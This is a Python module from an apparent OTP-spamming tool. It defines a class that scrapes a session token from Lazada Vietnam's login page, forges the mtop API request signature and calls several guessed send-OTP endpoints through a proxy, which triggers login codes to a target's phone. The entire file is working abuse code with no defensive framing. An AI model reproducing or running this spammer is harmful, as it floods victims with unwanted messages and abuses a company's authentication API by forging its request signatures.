"""
Lazada VN OTP spammer.
Uses Lazada's mtop API (Alibaba framework) to trigger OTP.
Flow: get cookies → compute sign → call mtop send API.
"""
import time
import hashlib
import json
import httpx
from src.base import BaseSpammer


class LazadaSpammer(BaseSpammer):
    name = "Lazada"
    country = "VN"

    _BASE = "https://acs-m.lazada.vn"
    _APP_KEY = "24677475"
    _LOGIN_PAGE = "https://member.lazada.vn/user/login"
    _HEADERS = {
        "Accept": "application/json",
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/136.0.0.0 Safari/537.36",
        "Origin": "https://member.lazada.vn",
        "Referer": "https://member.lazada.vn/user/login",
        "Accept-Language": "vi-VN,vi;q=0.9,en-US;q=0.8,en;q=0.7",
    }

    @staticmethod
    def _strip_phone(phone: str) -> str:
        """Lazada uses phone without leading 0: 986445057."""
        if phone.startswith("+84"):
            return phone[3:]
        if phone.startswith("84") and len(phone) > 9:
            return phone[2:]
        if phone.startswith("0"):
            return phone[1:]
        return phone

    @staticmethod
    def _compute_sign(token: str, ts: str, app_key: str, data: str) -> str:
        """Compute mtop sign: md5(token & timestamp & appKey & data)."""
        raw = f"{token}&{ts}&{app_key}&{data}"
        return hashlib.md5(raw.encode()).hexdigest()

    def _get_token(self, client: httpx.Client) -> str:
        """Visit login page to get _m_h5_tk cookie token."""
        try:
            client.get(self._LOGIN_PAGE, headers=self._HEADERS)
            tk = client.cookies.get("_m_h5_tk", "")
            # Format: "token_timestamp", extract token part
            return tk.split("_")[0] if "_" in tk else tk
        except Exception:
            return ""

    def _mtop_call(self, client: httpx.Client, token: str, api: str, data: dict) -> httpx.Response:
        """Make an mtop GET request with computed signature."""
        ts = str(int(time.time() * 1000))
        data_str = json.dumps(data, separators=(",", ":"))
        sign = self._compute_sign(token, ts, self._APP_KEY, data_str)

        url = f"{self._BASE}/h5/mtop.{api}/1.0/"
        params = {
            "jsv": "2.7.2",
            "appKey": self._APP_KEY,
            "t": ts,
            "sign": sign,
            "api": f"mtop.{api}",
            "v": "1.0",
            "type": "originaljson",
            "isSec": "1",
            "AntiCreep": "true",
            "timeout": "20000",
            "dataType": "json",
            "sessionOption": "AutoLoginOnly",
            "x-i18n-language": "vi",
            "x-i18n-regionID": "VN",
            "data": data_str,
            "_bx-v": "2.5.37",
        }
        return client.get(url, params=params, headers=self._HEADERS)

    def send(self, phone: str) -> bool:
        stripped = self._strip_phone(phone)
        try:
            with httpx.Client(
                timeout=15,
                proxy=self.get_proxy_url(),
                follow_redirects=True,
            ) as client:
                token = self._get_token(client)

                # Step 1: Check channel limit (warms up session)
                check_data = {
                    "phone": stripped,
                    "phonePrefixCode": "84",
                    "otpScene": "login",
                }
                self._mtop_call(client, token, "lazada.member.user.biz.checkmschannellimit", check_data)

                # Step 2: Send OTP via mtop
                send_data = {
                    "phone": stripped,
                    "phonePrefixCode": "84",
                    "otpScene": "login",
                    "deliveryType": "ZALO",
                    "bizScene": "pc_login_popup",
                }
                # Try known send API names
                for api_name in [
                    "lazada.member.user.biz.sendmscode",
                    "lazada.member.user.biz.sendsmscode",
                    "lazada.member.user.biz.sendotp",
                ]:
                    r = self._mtop_call(client, token, api_name, send_data)
                    if r.status_code == 200:
                        body = r.json()
                        ret = body.get("ret", [])
                        # mtop success: ret contains "SUCCESS::..."
                        if any("SUCCESS" in str(s) for s in ret):
                            return True
                return False
        except Exception:
            return False
